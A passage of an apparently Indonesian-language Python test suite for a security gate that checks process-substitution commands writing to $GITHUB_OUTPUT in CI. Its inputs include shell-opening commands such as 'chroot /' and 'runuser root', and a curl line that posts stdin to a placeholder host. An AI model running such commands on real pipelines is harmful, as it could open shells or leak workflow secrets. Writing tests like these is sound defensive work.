                        'tr --bogus a b: opsi asing membunuh tr sebelum membaca, alat mati: gerbang lolos (Audit 2662)', True)

    skenario_substitusi(tmp, 'sub1750',
                        '> >(sqlite3 --cmd "-lookaside" --help; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 --cmd bentuk panjang: nilai berawalan strip mati di prepare, alat mati: gerbang lolos (Audit 2663)', True)

    skenario_substitusi(tmp, 'sub1751',
                        '> >(sqlite3 -excel :memory:; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -excel: opsi tak dikenal biner 3.45.1, alat mati: gerbang lolos (Audit 2664)', True)

    skenario_substitusi(tmp, 'sub1752',
                        '> >(dd foo=bar; cat >> "$GITHUB_OUTPUT")',
                        'dd foo=bar: kunci operand asing membunuh dd sebelum membaca, alat mati: gerbang lolos (Audit 2665)', True)

    skenario_substitusi(tmp, 'sub1753',
                        '> >(fmt -w abc; cat >> "$GITHUB_OUTPUT")',
                        'fmt -w abc: nilai lebar bukan angka membunuh fmt sebelum membaca, alat mati: gerbang lolos (Audit 2666)', True)

    skenario_substitusi(tmp, 'sub1754',
                        '> >(rg -t rust pola; cat >> "$GITHUB_OUTPUT")',
                        'rg -t rust pola: -t pembawa tipe tertelan, pola terisi, alat menguras: gerbang gagal (Audit 2669)', False)

    skenario_substitusi(tmp, 'sub1755',
                        '> >(rg --generate man; cat >> "$GITHUB_OUTPUT")',
                        'rg --generate man: mode cetak informasional, alat tak membaca: gerbang lolos (Audit 2669)', True)

    skenario_substitusi(tmp, 'sub1756',
                        '> >(xargs -a /dev/null cat; cat >> "$GITHUB_OUTPUT")',
                        'xargs -a /dev/null cat: anak mewarisi stdin bersama, berkas argumen kosong membuat cat membaca stdin: gerbang gagal (Audit 2670)', False)

    skenario_substitusi(tmp, 'sub1757',
                        '> >(xargs -a /dev/null echo; cat >> "$GITHUB_OUTPUT")',
                        'xargs -a /dev/null echo: anak bukan pembaca stdin dan xargs sendiri tak menguras dari berkas: gerbang lolos (Audit 2670)', True)

    skenario_substitusi(tmp, 'sub1758',
                        '> >(linux32; cat >> "$GITHUB_OUTPUT")',
                        'linux32 tanpa program: menjalankan shell pembaca perintah dari stdin: gerbang gagal (Audit 2671)', False)

    skenario_substitusi(tmp, 'sub1759',
                        '> >(sqlite3 -maxwidth 5 :memory:; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -maxwidth 5: opsi hantu ditolak biner, alat mati sebelum membaca: gerbang lolos (Audit 2672)', True)

    skenario_substitusi(tmp, 'sub1760',
                        '> >(sqlite3 -unsafe-testing :memory:; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -unsafe-testing: opsi asli 3.45.1 mengeksekusi SQL terpipa, alat menguras: gerbang gagal (Audit 2672)', False)

    skenario_substitusi(tmp, 'sub1761',
                        '> >(dd bs=1KiB; cat >> "$GITHUB_OUTPUT")',
                        'dd bs=1KiB: sufiks KiB sah di coreutils, dd menyalin dari stdin: gerbang gagal (Audit 2673)', False)

    skenario_substitusi(tmp, 'sub1762',
                        '> >(split -b 1kB; cat >> "$GITHUB_OUTPUT")',
                        'split -b 1kB: sufiks kB sah di coreutils, split memotong stdin: gerbang gagal (Audit 2673)', False)

    skenario_substitusi(tmp, 'sub1763',
                        '> >(iconv -f UTF-8//IGNORE; cat >> "$GITHUB_OUTPUT")',
                        'iconv -f UTF-8//IGNORE: sufiks //IGNORE sah pada charset sah, iconv mengonversi stdin: gerbang gagal (Audit 2674)', False)

    skenario_substitusi(tmp, 'sub1764',
                        '> >(awk -- -x; cat >> "$GITHUB_OUTPUT")',
                        'awk -- -x: sesudah -- token strip adalah teks program yang sah, mawk menguras stdin: gerbang gagal (Audit 2675)', False)

    skenario_substitusi(tmp, 'sub1765',
                        '> >(dd bs=0; cat >> "$GITHUB_OUTPUT")',
                        'dd bs=0: ukuran blok nol ditolak biner sebagai invalid number, alat mati: gerbang lolos (Audit 2676)', True)

    skenario_substitusi(tmp, 'sub1766',
                        '> >(od -w0; cat >> "$GITHUB_OUTPUT")',
                        'od -w0: lebar nol membuat od tewas sebelum membaca, alat mati: gerbang lolos (Audit 2677)', True)

    skenario_substitusi(tmp, 'sub1767',
                        '> >(od -t zzz; cat >> "$GITHUB_OUTPUT")',
                        'od -t zzz: aksara tipe asing membunuh od saat urai, alat mati: gerbang lolos (Audit 2678)', True)

    skenario_substitusi(tmp, 'sub1768',
                        '> >(strings -e z; cat >> "$GITHUB_OUTPUT")',
                        'strings -e z: aksara encoding asing membunuh strings saat urai, alat mati: gerbang lolos (Audit 2678)', True)

    skenario_substitusi(tmp, 'sub1769',
                        '> >(split --suffix-length abc; cat >> "$GITHUB_OUTPUT")',
                        'split --suffix-length abc: nilai bukan angka membunuh split saat urai, alat mati: gerbang lolos (Audit 2679)', True)

    skenario_substitusi(tmp, 'sub1770',
                        '> >(stdbuf cat; cat >> "$GITHUB_OUTPUT")',
                        'stdbuf cat: tanpa opsi penyangga stdbuf mati rc=125 sebelum cat berjalan, alat mati: gerbang lolos (Audit 2680)', True)

    skenario_substitusi(tmp, 'sub1771',
                        '> >(timeout abc cat; cat >> "$GITHUB_OUTPUT")',
                        'timeout abc cat: durasi sampah membunuh timeout saat urai, alat mati: gerbang lolos (Audit 2681)', True)

    skenario_substitusi(tmp, 'sub1772',
                        '> >(nice --adjustment=abc cat; cat >> "$GITHUB_OUTPUT")',
                        'nice --adjustment=abc cat: nilai penyesuaian sampah membunuh nice saat urai, alat mati: gerbang lolos (Audit 2681)', True)

    skenario_substitusi(tmp, 'sub1773',
                        '> >(chroot; cat >> "$GITHUB_OUTPUT")',
                        'chroot telanjang: tanpa operand direktori chroot mati missing operand rc=125, alat mati: gerbang lolos (Audit 2682)', True)

    skenario_substitusi(tmp, 'sub1774',
                        '> >(chroot /; cat >> "$GITHUB_OUTPUT")',
                        'chroot / tanpa perintah: shell interaktif membaca stdin: gerbang gagal (Audit 2682)', False)

    skenario_substitusi(tmp, 'sub1775',
                        '> >(rg --sort bogus pola; cat >> "$GITHUB_OUTPUT")',
                        'item rg --sort bogus: nilai enum asing membunuh rg, gerbang lolos (Audit 2687)', True)

    skenario_substitusi(tmp, 'sub1776',
                        '> >(grep --binary-files=bogus pola; cat >> "$GITHUB_OUTPUT")',
                        'item grep --binary-files=bogus: nilai enum asing membunuh grep, gerbang lolos (Audit 2687)', True)

    skenario_substitusi(tmp, 'sub1777',
                        '> >(rg -t bogus pola; cat >> "$GITHUB_OUTPUT")',
                        'item rg -t bogus: nama tipe asing membunuh rg, gerbang lolos (Audit 2688)', True)

    skenario_substitusi(tmp, 'sub1778',
                        '> >(rg -r --generate pola; cat >> "$GITHUB_OUTPUT")',
                        'item rg -r --generate pola: --generate berposisi nilai -r, rg menguras, gerbang menolak (Audit 2689)', False)

    skenario_substitusi(tmp, 'sub1779',
                        '> >(timeout 5. cat; cat >> "$GITHUB_OUTPUT")',
                        'item timeout 5. cat: durasi titik-akhir diterima strtod, timeout menguras, gerbang menolak (Audit 2690)', False)

    skenario_substitusi(tmp, 'sub1780',
                        '> >(timeout -s BOGUS 5 cat; cat >> "$GITHUB_OUTPUT")',
                        'item timeout -s BOGUS: nama sinyal asing membunuh timeout, gerbang lolos (Audit 2691)', True)

    skenario_substitusi(tmp, 'sub1781',
                        '> >(taskset ff,ff cat; cat >> "$GITHUB_OUTPUT")',
                        'item taskset ff,ff: masker grup koma diterima biner, taskset menguras, gerbang menolak (Audit 2692)', False)

    skenario_substitusi(tmp, 'sub1782',
                        '> >(nice --adj=abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item nice --adj=abc: singkatan getopt_long lolos validasi 2681, gerbang lolos (Audit 2693)', True)

    skenario_substitusi(tmp, 'sub1783',
                        '> >(ionice -u abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item ionice -u abc: UID bukan angka membunuh ionice, gerbang lolos (Audit 2694)', True)

    skenario_substitusi(tmp, 'sub1784',
                        '> >(stdbuf -o abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item stdbuf -o abc: mode sampah membunuh stdbuf, gerbang lolos (Audit 2695)', True)

    skenario_substitusi(tmp, 'sub1785',
                        '> >(split -b 1m; cat >> "$GITHUB_OUTPUT")',
                        'item split -b 1m: sufiks m kecil diterima xstrtol, split menguras, gerbang menolak (Audit 2696)', False)

    skenario_substitusi(tmp, 'sub1786',
                        '> >(od --width=1K; cat >> "$GITHUB_OUTPUT")',
                        'item od --width=1K: sufiks membunuh parser lebar od, gerbang lolos (Audit 2697)', True)

    skenario_substitusi(tmp, 'sub1787',
                        '> >(iconv -f //IGNORE; cat >> "$GITHUB_OUTPUT")',
                        'item iconv -f //IGNORE: dasar kosong sah di glibc, iconv menguras, gerbang menolak (Audit 2698)', False)

    skenario_substitusi(tmp, 'sub1788',
                        '> >(unshare --help; cat >> "$GITHUB_OUTPUT")',
                        'item unshare --help: informasional tertelan vonis 1121, gerbang lolos (Audit 2699)', True)

    skenario_substitusi(tmp, 'sub1789',
                        '> >(su --help; cat >> "$GITHUB_OUTPUT")',
                        'item su --help: informasional tertelan blok 1107, gerbang lolos (Audit 2700)', True)

    skenario_substitusi(tmp, 'sub1790',
                        '> >(sudo -s --help; cat >> "$GITHUB_OUTPUT")',
                        'item sudo -s --help: --help menang atas mode shell, gerbang lolos (Audit 2701)', True)

    skenario_substitusi(tmp, 'sub1791',
                        '> >(xargs --help; cat >> "$GITHUB_OUTPUT")',
                        'item xargs --help: informasional tertelan xargs_sendiri, gerbang lolos (Audit 2702)', True)

    skenario_substitusi(tmp, 'sub1792',
                        '> >(runuser; cat >> "$GITHUB_OUTPUT")',
                        'item runuser telanjang: shell login root membaca stdin, gerbang menolak (Audit 2703)', False)

    skenario_substitusi(tmp, 'sub1793',
                        '> >(rg -e --type-add -; cat >> "$GITHUB_OUTPUT")',
                        'item rg -e --type-add -: --type-add nilai pembawa bukan definisi, gerbang menolak (Audit 2708)', False)

    skenario_substitusi(tmp, 'sub1794',
                        '> >(rg --type-add b:include:a --type-add a:*.a -t b pola; cat >> "$GITHUB_OUTPUT")',
                        'item rg include ke definisi sesudahnya: rg mati urutan, gerbang lolos (Audit 2709)', True)

    skenario_substitusi(tmp, 'sub1795',
                        '> >(unshare -h; cat >> "$GITHUB_OUTPUT")',
                        'item unshare -h: bantuan pendek informasional, gerbang lolos (Audit 2710)', True)

    skenario_substitusi(tmp, 'sub1796',
                        '> >(su --hel; cat >> "$GITHUB_OUTPUT")',
                        'item su --hel: singkatan bantuan informasional, gerbang lolos (Audit 2711)', True)

    skenario_substitusi(tmp, 'sub1797',
                        '> >(timeout --v 5 cat; cat >> "$GITHUB_OUTPUT")',
                        'item timeout --v 5 cat: singkatan ambigu membunuh timeout, gerbang lolos (Audit 2712)', True)

    skenario_substitusi(tmp, 'sub1798',
                        '> >(sudo --hel cat; cat >> "$GITHUB_OUTPUT")',
                        'item sudo --hel cat: sudo mati opsi tak dikenal, gerbang lolos (Audit 2713)', True)

    skenario_substitusi(tmp, 'sub1799',
                        '> >(runuser -g root -u root; cat >> "$GITHUB_OUTPUT")',
                        'item runuser -g root -u root: runuser mati tanpa perintah, gerbang lolos (Audit 2714)', True)

    skenario_substitusi(tmp, 'sub1800',
                        '> >(runuser root; cat >> "$GITHUB_OUTPUT")',
                        'item runuser root: shell login pengguna menguras, gerbang menolak (Audit 2715)', False)

    skenario_substitusi(tmp, 'sub1801',
                        '> >(split - hasil; cat >> "$GITHUB_OUTPUT")',
                        'item split - hasil: operand - adalah stdin split, gerbang menolak (Audit 2716)', False)

    skenario_substitusi(tmp, 'sub1802',
                        '> >(read baris; cat >> "$GITHUB_OUTPUT")',
                        'item read baris: builtin read menelan baris bersama, gerbang menolak (Audit 2717)', False)

    skenario_substitusi(tmp, 'sub1803',
                        '> >(sg; cat >> "$GITHUB_OUTPUT")',
                        'item sg telanjang: sg mati grup wajib, gerbang lolos (Audit 2718)', True)

    skenario_substitusi(tmp, 'sub1804',
                        '> >(flock -w abc /tmp/x cat; cat >> "$GITHUB_OUTPUT")',
                        'item flock -w abc: flock mati nilai waktu, gerbang lolos (Audit 2719)', True)

    skenario_substitusi(tmp, 'sub1805',
                        '> >(watch -n abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item watch -n abc cat: watch mati nilai interval, gerbang lolos (Audit 2720)', True)

    skenario_substitusi(tmp, 'sub1806',
                        '> >(choom -n abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item choom -n abc cat: choom mati nilai penyesuaian, gerbang lolos (Audit 2721)', True)

    skenario_substitusi(tmp, 'sub1807',
                        '> >(uclampset -m abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item uclampset -m abc cat: uclampset mati nilai util, gerbang lolos (Audit 2722)', True)

    skenario_substitusi(tmp, 'sub1808',
                        '> >(prlimit --cpu=abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item prlimit --cpu=abc cat: prlimit mati nilai batas, gerbang lolos (Audit 2723)', True)

    skenario_substitusi(tmp, 'sub1809',
                        '> >(strace -s abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item strace -s abc cat: strace mati nilai batas string, gerbang lolos (Audit 2724)', True)

    skenario_substitusi(tmp, 'sub1810',
                        '> >(xargs -n abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item xargs -n abc cat: xargs mati nilai numerik, gerbang lolos (Audit 2725)', True)

    skenario_substitusi(tmp, 'sub1811',
                        '> >(taskset -c xyz cat; cat >> "$GITHUB_OUTPUT")',
                        'item taskset -c xyz cat: taskset mati daftar CPU, gerbang lolos (Audit 2726)', True)

    skenario_substitusi(tmp, 'sub1812',
                        '> >(cut -f abc; cat >> "$GITHUB_OUTPUT")',
                        'item cut -f abc: cut mati nilai daftar, gerbang lolos (Audit 2727)', True)

    skenario_substitusi(tmp, 'sub1813',
                        '> >(sort -k abc; cat >> "$GITHUB_OUTPUT")',
                        'item sort -k abc: sort mati spesifikasi kunci, gerbang lolos (Audit 2728)', True)

    skenario_substitusi(tmp, 'sub1814',
                        '> >(runuser --session-command cat root; cat >> "$GITHUB_OUTPUT")',
                        'item runuser --session-command cat root: nilai perintah kini ditelan, gerbang menolak (Audit 2731)', False)

    skenario_substitusi(tmp, 'sub1815',
                        '> >(sort -k +1; cat >> "$GITHUB_OUTPUT")',
                        'item sort -k +1: bentuk usang +POS kini sah, gerbang menolak (Audit 2732)', False)

    skenario_substitusi(tmp, 'sub1816',
                        '> >(uclampset -m +5 cat; cat >> "$GITHUB_OUTPUT")',
                        'item uclampset -m +5 cat: nilai bertanda + kini sah, gerbang menolak (Audit 2733)', False)

    skenario_substitusi(tmp, 'sub1817',
                        '> >(flock -E +5 berkas cat; cat >> "$GITHUB_OUTPUT")',
                        'item flock -E +5 berkas cat: kode keluar bertanda + kini sah, gerbang menolak (Audit 2734)', False)

    skenario_substitusi(tmp, 'sub1818',
                        '> >(xargs -eh cat; cat >> "$GITHUB_OUTPUT")',
                        'item xargs -eh cat: huruf nilai -e tak lagi divonis bantuan, gerbang menolak (Audit 2735)', False)

    skenario_substitusi(tmp, 'sub1819',
                        '> >(runuser -c; cat >> "$GITHUB_OUTPUT")',
                        'item runuser -c: opsi menggantung mati urai, gerbang lolos (Audit 2736)', True)

    skenario_substitusi(tmp, 'sub1820',
                        '> >(read -t 0; cat >> "$GITHUB_OUTPUT")',
                        'item read -t 0: read nol byte tak menguras, gerbang lolos (Audit 2737)', True)

    skenario_substitusi(tmp, 'sub1821',
                        '> >(taskset -c 0-3:0 cat; cat >> "$GITHUB_OUTPUT")',
                        'item taskset -c 0-3:0 cat: stride 0 mati di biner, gerbang lolos (Audit 2738)', True)

    skenario_substitusi(tmp, 'sub1822',
                        '> >(prlimit --cpu=:5 cat; cat >> "$GITHUB_OUTPUT")',
                        'item prlimit --cpu=:5 cat: sisi lunak kosong mati di biner, gerbang lolos (Audit 2739)', True)

    skenario_substitusi(tmp, 'sub1823',
                        '> >(uniq -f abc; cat >> "$GITHUB_OUTPUT")',
                        'item uniq -f abc: uniq mati nilai angka, gerbang lolos (Audit 2740)', True)

    skenario_substitusi(tmp, 'sub1824',
                        '> >(sort --parallel=abc; cat >> "$GITHUB_OUTPUT")',
                        'item sort --parallel=abc: sort mati nilai, gerbang lolos (Audit 2741)', True)

    skenario_substitusi(tmp, 'sub1825',
                        '> >(tail -s abc; cat >> "$GITHUB_OUTPUT")',
                        'item tail -s abc: tail mati nilai, gerbang lolos (Audit 2742)', True)

    skenario_substitusi(tmp, 'sub1826',
                        '> >(wc --total=abc; cat >> "$GITHUB_OUTPUT")',
                        'item wc --total=abc: wc mati nilai enum, gerbang lolos (Audit 2743)', True)

    skenario_substitusi(tmp, 'sub1827',
                        '> >(od -A q; cat >> "$GITHUB_OUTPUT")',
                        'item od -A q: od mati nilai radix, gerbang lolos (Audit 2744)', True)

    skenario_substitusi(tmp, 'sub1828',
                        '> >(strings --unicode=abc; cat >> "$GITHUB_OUTPUT")',
                        'item strings --unicode=abc: strings mati nilai, gerbang lolos (Audit 2745)', True)

    skenario_substitusi(tmp, 'sub1829',
                        '> >(b2sum -l 8; cat >> "$GITHUB_OUTPUT")',
                        'item b2sum -l 8: b2sum menguras lewat -l sah, gerbang menolak (Audit 2746)', False)

    skenario_substitusi(tmp, 'sub1830',
                        '> >(numfmt --padding=abc; cat >> "$GITHUB_OUTPUT")',
                        'item numfmt --padding=abc: numfmt mati nilai, gerbang lolos (Audit 2747)', True)

    skenario_substitusi(tmp, 'sub1831',
                        '> >(nl --number-width=abc; cat >> "$GITHUB_OUTPUT")',
                        'item nl --number-width=abc: nl mati nilai, gerbang lolos (Audit 2748)', True)

    skenario_substitusi(tmp, 'sub1832',
                        '> >(pr --width=abc; cat >> "$GITHUB_OUTPUT")',
                        'item pr --width=abc: pr mati nilai, gerbang lolos (Audit 2749)', True)

    skenario_substitusi(tmp, 'sub1833',
                        '> >(ptx --width=abc; cat >> "$GITHUB_OUTPUT")',
                        'item ptx --width=abc: ptx mati nilai, gerbang lolos (Audit 2750)', True)

    skenario_substitusi(tmp, 'sub1834',
                        '> >(expand --tabs=abc; cat >> "$GITHUB_OUTPUT")',
                        'item expand --tabs=abc: expand mati nilai, gerbang lolos (Audit 2751)', True)

    skenario_substitusi(tmp, 'sub1835',
                        '> >(xz --threads=abc; cat >> "$GITHUB_OUTPUT")',
                        'item xz --threads=abc: xz mati nilai, gerbang lolos (Audit 2752)', True)

    skenario_substitusi(tmp, 'sub1836',
                        '> >(chpasswd -c BOGUS99; cat >> "$GITHUB_OUTPUT")',
                        'item chpasswd -c BOGUS99: chpasswd mati metode, gerbang lolos (Audit 2753)', True)

    skenario_substitusi(tmp, 'sub1837',
                        '> >(uconv -f bogus99; cat >> "$GITHUB_OUTPUT")',
                        'item uconv -f bogus99: uconv mati charset, gerbang lolos (Audit 2754)', True)

    skenario_substitusi(tmp, 'sub1838',
                        '> >(piconv -f bogus99 -t UTF-8; cat >> "$GITHUB_OUTPUT")',
                        'item piconv -f bogus99: piconv mati encoding, gerbang lolos (Audit 2755)', True)

    skenario_substitusi(tmp, 'sub1839',
                        '> >(shasum -a abc; cat >> "$GITHUB_OUTPUT")',
                        'item shasum -a abc: shasum mati algoritma, gerbang lolos (Audit 2756)', True)

    skenario_substitusi(tmp, 'sub1840',
                        '> >(logger -p abc; cat >> "$GITHUB_OUTPUT")',
                        'item logger -p abc: logger mati prioritas, gerbang lolos (Audit 2757)', True)

    skenario_substitusi(tmp, 'sub1841',
                        '> >(pod2text --width=abc; cat >> "$GITHUB_OUTPUT")',
                        'item pod2text --width=abc: pod2text mati lebar, gerbang lolos (Audit 2758)', True)

    skenario_substitusi(tmp, 'sub1842',
                        '> >(grep -d xyz dua; cat >> "$GITHUB_OUTPUT")',
                        'item grep -d xyz dua: grep mati nilai enum, gerbang lolos (Audit 2759)', True)

    skenario_substitusi(tmp, 'sub1843',
                        '> >(env --block-signal=abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item env --block-signal=abc cat: env mati sinyal, gerbang lolos (Audit 2760)', True)

    skenario_substitusi(tmp, 'sub1844',
                        '> >(ssh-agent -t abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item ssh-agent -t abc cat: ssh-agent mati masa hidup, gerbang lolos (Audit 2761)', True)

    skenario_substitusi(tmp, 'sub1845',
                        '> >(systemd-cat -p abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item systemd-cat -p abc cat: systemd-cat mati prioritas, gerbang lolos (Audit 2762)', True)

    skenario_substitusi(tmp, 'sub1846',
                        '> >(unshare --setuid=abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item unshare --setuid=abc cat: unshare mati uid, gerbang lolos (Audit 2763)', True)

    skenario_substitusi(tmp, 'sub1847',
                        '> >(setpriv --securebits=+abc cat; cat >> "$GITHUB_OUTPUT")',
                        'item setpriv --securebits=+abc cat: setpriv mati nama, gerbang lolos (Audit 2764)', True)

    skenario_substitusi(tmp, 'sub1848',
                        '> >(join -1 abc - /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'item join -1 abc: join mati nomor bidang, gerbang lolos (Audit 2765)', True)

    skenario_substitusi(tmp, 'sub1849',
                        '> >(csplit - {abc}; cat >> "$GITHUB_OUTPUT")',
                        'item csplit - {abc}: csplit mati pola, gerbang lolos (Audit 2766)', True)

    skenario_substitusi(tmp, 'sub1850',
                        '> >(cmp -n abc - /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'item cmp -n abc: cmp mati nilai byte, gerbang lolos (Audit 2767)', True)

    skenario_substitusi(tmp, 'sub1851',
                        '> >(diff --width abc - /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'item diff --width abc: diff mati lebar, gerbang lolos (Audit 2768)', True)

    skenario_substitusi(tmp, 'sub1852',
                        '> >(du --files0-from=- --max-depth=abc; cat >> "$GITHUB_OUTPUT")',
                        'item du --max-depth=abc: du mati kedalaman, gerbang lolos (Audit 2769)', True)

    skenario_substitusi(tmp, 'sub1853',
                        '> >(tar -tf - -b abc; cat >> "$GITHUB_OUTPUT")',
                        'item tar -b abc: tar mati faktor blok, gerbang lolos (Audit 2770)', True)

    skenario_substitusi(tmp, 'sub1854',
                        '> >(ffmpeg -t abc -i - -f null -; cat >> "$GITHUB_OUTPUT")',
                        'item ffmpeg -t abc: ffmpeg mati durasi, gerbang lolos (Audit 2771)', True)

    skenario_substitusi(tmp, 'sub1855',
                        '> >(ssh -p abc host; cat >> "$GITHUB_OUTPUT")',
                        'item ssh -p abc: ssh mati port, gerbang lolos (Audit 2772)', True)

    skenario_substitusi(tmp, 'sub1856',
                        '> >(make -jabc -f -; cat >> "$GITHUB_OUTPUT")',
                        'item make -jabc: make mati hitungan job, gerbang lolos (Audit 2773)', True)

    skenario_substitusi(tmp, 'sub1857',
                        '> >(tree --fromfile - -L abc; cat >> "$GITHUB_OUTPUT")',
                        'item tree -L abc: tree mati level, gerbang lolos (Audit 2774)', True)

    skenario_substitusi(tmp, 'sub1858',
                        '> >(curl --max-time abc -d @- https://x.invalid; cat >> "$GITHUB_OUTPUT")',
                        'item curl --max-time abc: curl mati batas waktu, gerbang lolos (Audit 2775)', True)

    skenario_substitusi(tmp, 'sub1859',
                        '> >(flock -E ++5 /tmp/x cat; cat >> "$GITHUB_OUTPUT")',
                        'item flock -E ++5: kode keluar asing membunuh flock, gerbang lolos tanpa crash (Audit 2780)', True)

    skenario_substitusi(tmp, 'sub1860',
                        '> >(ssh host echo -p abc; cat >> "$GITHUB_OUTPUT")',
                        'item ssh host echo -p abc: -p sesudah tujuan kata perintah jauh, gerbang menolak (Audit 2781)', False)

    skenario_substitusi(tmp, 'sub1861',
                        '> >(tree -P -L --fromfile .; cat >> "$GITHUB_OUTPUT")',
                        'item tree -P -L --fromfile .: -L nilai pola -P bukan level, gerbang menolak (Audit 2782)', False)

    skenario_substitusi(tmp, 'sub1862',
                        '> >(diff --label --width - /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'item diff --label --width -: --width nilai --label bukan opsi lebar, gerbang menolak (Audit 2783)', False)

    skenario_substitusi(tmp, 'sub1863',
                        '> >(tar -fb0 -T - -c; cat >> "$GITHUB_OUTPUT")',
                        'item tar -fb0 -T -: b ekor nilai -f bukan faktor blok, gerbang menolak (Audit 2784)', False)

    skenario_substitusi(tmp, 'sub1864',
                        '> >(tar --record-size=10k -tf -; cat >> "$GITHUB_OUTPUT")',
                        'item tar --record-size=10k: sufiks k kecil kini sah, gerbang menolak (Audit 2785)', False)

    skenario_substitusi(tmp, 'sub1865',
                        '> >(cmp -n +5 - /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'item cmp -n +5: byte bertanda + kini sah, gerbang menolak (Audit 2786)', False)

    skenario_substitusi(tmp, 'sub1866',
                        '> >(csplit - 2 {1} {2}; cat >> "$GITHUB_OUTPUT")',
                        'item csplit {1} {2}: pengulangan berurutan membunuh csplit, gerbang lolos (Audit 2787)', True)

    skenario_substitusi(tmp, 'sub1867',
                        '> >(env --block-signal= cat; cat >> "$GITHUB_OUTPUT")',
                        'item env --block-signal= cat: daftar sinyal kosong sah, gerbang menolak (Audit 2788)', False)

    skenario_substitusi(tmp, 'sub1868',
                        '> >(tail -s 1e2; cat >> "$GITHUB_OUTPUT")',
                        'item tail -s 1e2: jeda eksponen kini sah, gerbang menolak (Audit 2789)', False)

    skenario_substitusi(tmp, 'sub1869',
                        '> >(logger -p USER.ERR; cat >> "$GITHUB_OUTPUT")',
                        'item logger -p USER.ERR: prioritas huruf besar kini sah, gerbang menolak (Audit 2790)', False)

    skenario_substitusi(tmp, 'sub1870',
                        '> >(setpriv --bounding-set=+landlock cat; cat >> "$GITHUB_OUTPUT")',
                        'item setpriv +landlock: bukan capability, setpriv mati, gerbang lolos (Audit 2791)', True)

    skenario_substitusi(tmp, 'sub1871',
                        '> >(join -e -1 - /tmp/j2; cat >> "$GITHUB_OUTPUT")',
                        'item join -e -1: -1 nilai -e bukan opsi bidang, gerbang menolak (Audit 2792)', False)

    skenario_substitusi(tmp, 'sub1872',
                        '> >(ffmpeg -t 100:00 -i - -f null -; cat >> "$GITHUB_OUTPUT")',
                        'item ffmpeg -t 100:00: durasi dua ruas komponen pertama >= 60 membunuh ffmpeg, gerbang lolos (Audit 2793)', True)

    skenario_substitusi(tmp, 'sub1873',
                        '> >(sort --batch-size=+3 -; cat >> "$GITHUB_OUTPUT")',
                        'item sort --batch-size=+3: hitungan bertanda + kini sah, gerbang menolak (Audit 2794)', False)

    skenario_substitusi(tmp, 'sub1874',
                        '> >(xz --threa=abc -; cat >> "$GITHUB_OUTPUT")',
                        'item xz --threa=abc: singkatan opsi panjang kini divalidasi, gerbang lolos (Audit 2795)', True)

    skenario_substitusi(tmp, 'sub1875',
                        '> >(xz --memlimit=5k -; cat >> "$GITHUB_OUTPUT")',
                        'item xz --memlimit=5k: sufiks k kecil kini sah, gerbang menolak (Audit 2796)', False)

    skenario_substitusi(tmp, 'sub1876',
                        '> >(python3 --check-hash-based-pycs xyz; cat >> "$GITHUB_OUTPUT")',
                        'item python --check-hash-based-pycs xyz: nilai asing membunuh python, gerbang lolos (Audit 2797)', True)

    skenario_substitusi(tmp, 'sub1877',
                        '> >(python3 -X utf8=2; cat >> "$GITHUB_OUTPUT")',
                        'item python -X utf8=2: nilai -X per-kunci kini divalidasi, gerbang lolos (Audit 2798)', True)

    skenario_substitusi(tmp, 'sub1878',
                        '> >(node --input-type xyz; cat >> "$GITHUB_OUTPUT")',
                        'item node --input-type xyz: nilai di luar enum membunuh node, gerbang lolos (Audit 2799)', True)

    skenario_substitusi(tmp, 'sub1879',
                        '> >(node --max-old-space-size=abc; cat >> "$GITHUB_OUTPUT")',
                        'item node --max-old-space-size=abc: nilai ukuran V8 non-numerik membunuh node, gerbang lolos (Audit 2800)', True)

    skenario_substitusi(tmp, 'sub1880',
                        '> >(node --experimental-foo; cat >> "$GITHUB_OUTPUT")',
                        'item node --experimental-foo: keluarga awalan node kini keanggotaan tertutup, gerbang lolos (Audit 2801)', True)

    skenario_substitusi(tmp, 'sub1881',
                        '> >(node --use-largepages xyz; cat >> "$GITHUB_OUTPUT")',
                        'item node --use-largepages xyz: nilai di luar {off, on} membunuh node, gerbang lolos (Audit 2802)', True)

    skenario_substitusi(tmp, 'sub1882',
                        '> >(node --stack-size=100; cat >> "$GITHUB_OUTPUT")',
                        'item node --stack-size=100: opsi V8 nyata yang tak dikenal gerbang kini menguras, gerbang menolak (Audit 2803)', False)

    skenario_substitusi(tmp, 'sub1883',
                        '> >(awk -v foo {print}; cat >> "$GITHUB_OUTPUT")',
                        'item awk -v foo: nilai -v tanpa penugasan nama=nilai membunuh awk, gerbang lolos (Audit 2804)', True)

    skenario_substitusi(tmp, 'sub1884',
                        '> >(perl -Z -ne print; cat >> "$GITHUB_OUTPUT")',
                        'item perl -Z: saklar tak dikenal membunuh perl, gerbang lolos (Audit 2805)', True)

    skenario_substitusi(tmp, 'sub1885',
                        '> >(perl -CZ -ne print; cat >> "$GITHUB_OUTPUT")',
                        'item perl -CZ: huruf -C di luar himpunan sah membunuh perl, gerbang lolos (Audit 2806)', True)

    skenario_substitusi(tmp, 'sub1886',
                        '> >(sqlite3 -vfs bogus; cat >> "$GITHUB_OUTPUT")',
                        'item sqlite3 -vfs bogus: nama VFS tak terdaftar membunuh sqlite3, gerbang lolos (Audit 2807)', True)

    skenario_substitusi(tmp, 'sub1887',
                        '> >(jq --argjson a bukan .; cat >> "$GITHUB_OUTPUT")',
                        'item jq --argjson bukan-JSON: nilai --argjson tak sah membunuh jq, gerbang lolos (Audit 2808)', True)

    skenario_substitusi(tmp, 'sub1888',
